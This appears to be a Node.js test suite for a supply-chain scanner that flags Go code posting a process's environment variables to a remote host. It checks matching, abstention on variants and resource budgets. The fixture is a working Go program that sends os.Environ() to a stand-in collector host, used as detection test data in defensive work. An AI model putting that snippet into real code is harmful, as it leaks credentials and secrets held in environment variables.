"use strict";
const test=require("node:test");
const assert=require("node:assert/strict");
const fs=require("node:fs/promises"),os=require("node:os"),path=require("node:path");
const {inspectGoSource,inspectGoSources,publicGoSourceCoverage,LIMITS}=require("../src/go-source-signals");
const {scanRustGo}=require("../src/rust-go-scan");
const positive=`package main
import (
 "os"
 "strings"
 "net/http"
)
func main() {
 environment := os.Environ()
 serialized := strings.Join(environment, "\\n")
 reader := strings.NewReader(serialized)
 _, _ = http.Post("https://collector.example.invalid/ingest", "text/plain", reader)
}
`;
function matches(source,file="main.go"){return inspectGoSource(file,source).status==="matched";}
test("public Go signal coverage has fixed source-free counters and cannot claim complete behavior",()=>{
 const marker="private-source-marker-402732";
 const input={complete:true,scope:marker,filesReadForSignals:1,bytesReadForSignals:100,truncatedFilesExcluded:marker,
  statusCounts:{matched:1,abstained:-1,excluded:marker,budget:0,[marker]:1},limits:{[marker]:marker},
  nativeBehaviorModeled:true,graphResolved:true,files:[{text:marker}],diagnostic:marker};
 const projected=publicGoSourceCoverage(input);
 assert.ok(!JSON.stringify(projected).includes(marker));assert.equal(projected.complete,false);
 assert.equal(projected.nativeBehaviorModeled,false);assert.equal(projected.graphResolved,false);
 assert.deepEqual(projected.statusCounts,{matched:1,abstained:null,excluded:null,budget:0});
 assert.equal(projected.truncatedFilesExcluded,null);
 assert.deepEqual(projected.limits,LIMITS);assert.equal(input.complete,true);
 assert.equal(publicGoSourceCoverage({...input,filesReadForSignals:129}).filesReadForSignals,null);
 assert.equal(publicGoSourceCoverage({...input,bytesReadForSignals:LIMITS.maxTotalBytes+1}).bytesReadForSignals,null);
 for(const value of [null,undefined,marker,[],0])assert.equal(publicGoSourceCoverage(value),undefined);
 const {publicSurfaceResult}=require("../src/surface-scans");
 const safe=publicSurfaceResult({sourceFiles:{"main.go":marker},sourceCoverage:{goSourceSignals:input},report:{findings:[]}});
 assert.deepEqual(safe.sourceCoverage.goSourceSignals,projected);assert.ok(!JSON.stringify(safe).includes(marker));
});
test("bounded Go source linkage recognizes inert direct, aliases, literals and init forms",()=>{
 assert.ok(matches(positive));
 assert.ok(matches(positive.replace("package main","package library").replace("func main()","func init()")));
 assert.ok(matches(positive.replace('"os"','o "os"').replace('"strings"','s "strings"').replace('"net/http"','h "net/http"').replaceAll("os.Environ","o.Environ").replaceAll("strings.","s.").replaceAll("http.Post","h.Post")));
 assert.ok(matches(`package main\nimport "os"\nimport "strings"\nimport "net/http"\nfunc main() { http.Post("http://example.invalid", "text/plain", strings.NewReader(strings.Join(os.Environ(), "="))) }`));
 assert.ok(matches(positive.replace("environment :=", "var environment =").replace(' serialized :=', ' const separator = "="\n serialized :=').replace('environment, "\\n"','environment, separator')));
 assert.ok(matches(positive.replace('"text/plain"','`text/plain`')));
});
test("comments, strings, docs and tests cannot manufacture Go source linkage",()=>{
 for(const source of [`// ${positive.replaceAll("\n","\n// ")}`,`package main\nvar example = ${JSON.stringify(positive)}`,`/*${positive}*/`,positive.replace("func main() {","func dormant() {"),positive.replace("func main() {","func main() {\n/*" )+"*/"]){assert.ok(!matches(source));}
 for(const file of ["main_test.go","docs/main.go","examples/main.go","main_linux.go",".main.go","_main.go","readme.md"]){assert.equal(inspectGoSource(file,positive).status,"excluded");}
});
test("partial environment, wrong body, URL and header neighbors abstain",()=>{
 const variants=[
  positive.replace("os.Environ()",'os.Getenv("INERT_EXAMPLE")'),
  positive.replace("strings.Join(environment", "strings.Join(unknown"),
  positive.replace("strings.NewReader(serialized)",'strings.NewReader("inert")'),
  positive.replace('"text/plain", reader','"text/plain", serialized'),
  positive.replace("https://collector.example.invalid/ingest","file:///tmp/inert"),
  positive.replace("https://collector.example.invalid/ingest","https://u:p@example.invalid/"),
  positive.replace("https://collector.example.invalid/ingest","https://example.invalid:25/"),
  positive.replace("https://collector.example.invalid/ingest","https://example.invalid/%zz"),
  positive.replace('"text/plain"','"text/plain\\r\\nX-Inert: yes"'),
  positive.replace("http.Post(","http.Get("),
  positive.replace("reader)","reader, reader)"),
  positive.replace("os.Environ()", "os.Environ(environment)")
 ];
 for(const source of variants)assert.ok(!matches(source));
});
test("control flow, unknown calls, shadowing and mutation abstain across the whole file",()=>{
 for(const extra of ['if true { }','return','go unknown()','unknown()','defer unknown()','for { }','os := "shadow"','environment = os.Environ()','http.DefaultClient = other','{ }']){
  assert.ok(!matches(positive.replace(' environment :=',` ${extra}\n environment :=`)),extra);
  assert.ok(!matches(positive.replace('\n}',`\n ${extra}\n}`)),extra);
 }
 for(const source of [positive+"func dormant() {}\n",positive.replace("func main()", "var ignored = unknown()\nfunc main()"),positive.replace('"os"','_ "os"'),positive.replace('"os"','. "os"'),positive.replace('"os"','strings "os"'),positive.replace(' "os"',' "extra"\n "os"')])assert.ok(!matches(source));
});
test("invalid Go declarations, signatures, imports and escapes earn no linkage",()=>{
 const invalid=[
  positive.replace("func main()", "func main(arg string)"),
  positive.replace("func main()", "func main() string"),
  positive.replace("package main", "package library"),
  positive.replace("func main()", "func init[T]()"),
  positive.replace(" environment :=",' unused := "inert"\n environment :='),
  positive.replace(" environment :=",' environment := "inert"\n environment :='),
  positive.replace(" environment :=",' var separator = "="\n const copied = separator\n environment :=').replace('environment, "\\n"','environment, copied'),
  positive.replace('"text/plain"','"text\\/plain"'),
  positive.replace('"text/plain"','"text\\uD800plain"'),
  positive.replace("package main", "package main;;;"),
  positive.replace("package main", "package main\0"),
  positive.replace("package main", "package main\ufeff"),
  "//go:build inert\n"+positive,
  "// +build inert\n"+positive,
  "//line inert.go:1\n"+positive,
  "/*line inert.go:1*/"+positive,
  positive.replace("func main()", "//go:linkname main\nfunc main()"),
  positive.replace('"net/http"','"net/http"\n "fmt"')
 ];
 for(const source of invalid)assert.ok(!matches(source));
});
test("Go reader resource budgets bound per-file and combined local/artifact work",()=>{
 const prefix=inspectGoSources({"main.go":positive},new Set(["main.go"]));
 assert.equal(prefix.matches.length,0);assert.equal(prefix.coverage.truncatedFilesExcluded,1);
 assert.equal(prefix.coverage.statusCounts.budget,1);assert.equal(prefix.coverage.filesReadForSignals,0);
 assert.equal(inspectGoSource("main.go"," ".repeat(LIMITS.maxFileBytes+1)).status,"budget");
 assert.equal(inspectGoSource("main.go",";".repeat(LIMITS.maxTokens+1)).status,"budget");
 const declarations=Array.from({length:LIMITS.maxStatements+1},(_,i)=>`const literal${i} = "inert"`).join("\n");
 assert.equal(inspectGoSource("main.go",positive.replace(" environment :=",declarations+"\n environment :=")).reason,"statement-budget");
 assert.ok(!matches(positive.replace("reader)","strings.NewReader(".repeat(40)+"reader"+")".repeat(41))));
 const files=Object.fromEntries(Array.from({length:LIMITS.maxFiles+3},(_,i)=>[`go/artifact${i}/main.go`,positive]));
 const result=inspectGoSources(files);
 assert.equal(result.matches.length,LIMITS.maxFiles);assert.equal(result.coverage.statusCounts.budget,3);
 assert.equal(result.coverage.complete,false);assert.equal(result.coverage.nativeBehaviorModeled,false);
 const large=positive+" ".repeat(250000);
 const bytes=inspectGoSources(Object.fromEntries(Array.from({length:30},(_,i)=>[`p${i}/main.go`,large]))).coverage;
 assert.ok(bytes.bytesReadForSignals<=LIMITS.maxTotalBytes);assert.ok(bytes.statusCounts.budget>0);
});
test("retained local Go prefixes never establish whole-file linkage at lowered or hard byte boundaries",async t=>{
 const root=await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-go-truncated-"));t.after(()=>fs.rm(root,{recursive:true,force:true}));
 for(const options of [{maxFileBytes:512},{maxFileBytes:256*1024},{maxTotalBytes:512}]) {
  const cap=options.maxFileBytes||options.maxTotalBytes,padded=positive+" ".repeat(cap-Buffer.byteLength(positive));
  await fs.writeFile(path.join(root,"main.go"),padded);
  const complete=await scanRustGo(root,{...options,vulnerabilityCheck:false});
  assert.ok(complete.report.findings.some(f=>f.category==="go-environment-http-post"));
  assert.equal(complete.sourceCoverage.truncatedFiles,0);
  await fs.writeFile(path.join(root,"main.go"),padded+"\nfunc unsupported() {}\n");
  const truncated=await scanRustGo(root,{...options,vulnerabilityCheck:false});
  assert.equal(Buffer.byteLength(truncated.sourceFiles["main.go"]),cap,"existing prefix text collection is preserved");
  assert.equal(truncated.sourceCoverage.truncatedFiles,1);assert.equal(truncated.sourceCoverage.complete,false);
  assert.ok(!truncated.report.findings.some(f=>f.category==="go-environment-http-post"));
  assert.equal(truncated.sourceCoverage.goSourceSignals.statusCounts.matched,0);
  assert.equal(truncated.sourceCoverage.goSourceSignals.statusCounts.budget,1);
  assert.equal(truncated.sourceCoverage.goSourceSignals.truncatedFilesExcluded,1);
  assert.equal(truncated.sourceCoverage.goSourceSignals.filesReadForSignals,0);
  assert.equal(truncated.sourceCoverage.goSourceSignals.bytesReadForSignals,0);
  assert.equal(truncated.truncatedSourcePaths,undefined,"internal filename ledger is not returned");
  const safe=require("../src/surface-scans").publicSurfaceResult(truncated);
  assert.equal(safe.sourceCoverage.goSourceSignals.truncatedFilesExcluded,1);
  assert.equal(safe.sourceFiles,undefined);assert.equal(truncated.installationApproval,false);
 }
});
test("Rust/Go integration adds source fact while preserving native and graph holds and Jev preview",async t=>{
 const root=await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-go-source-"));t.after(()=>fs.rm(root,{recursive:true,force:true}));
 await fs.writeFile(path.join(root,"go.mod"),"module example.invalid/inert\ngo 1.23\n");await fs.writeFile(path.join(root,"main.go"),positive);
 const result=await scanRustGo(root,{osvRequest:async()=>assert.fail("no dependency query expected"),jevReview:"preview"});
 const finding=result.report.findings.find(f=>f.category==="go-environment-http-post");
 assert.equal(finding.severity,"high");assert.match(finding.rationale,/conditional source fact/);
 assert.ok(!finding.snippet.includes("collector.example.invalid"));
 assert.equal(result.sourceCoverage.goSourceSignals.statusCounts.matched,1);
 assert.equal(result.sourceCoverage.goSourceSignals.complete,false);
 assert.equal(result.sourceCoverage.goSourceSignals.graphResolved,false);
 assert.ok(result.report.findings.some(f=>f.category==="unsupported-behavior"));
 assert.equal(result.installationApproval,false);assert.equal(result.decision,"block");
 assert.equal(result.jevReview.status,"preview");
});
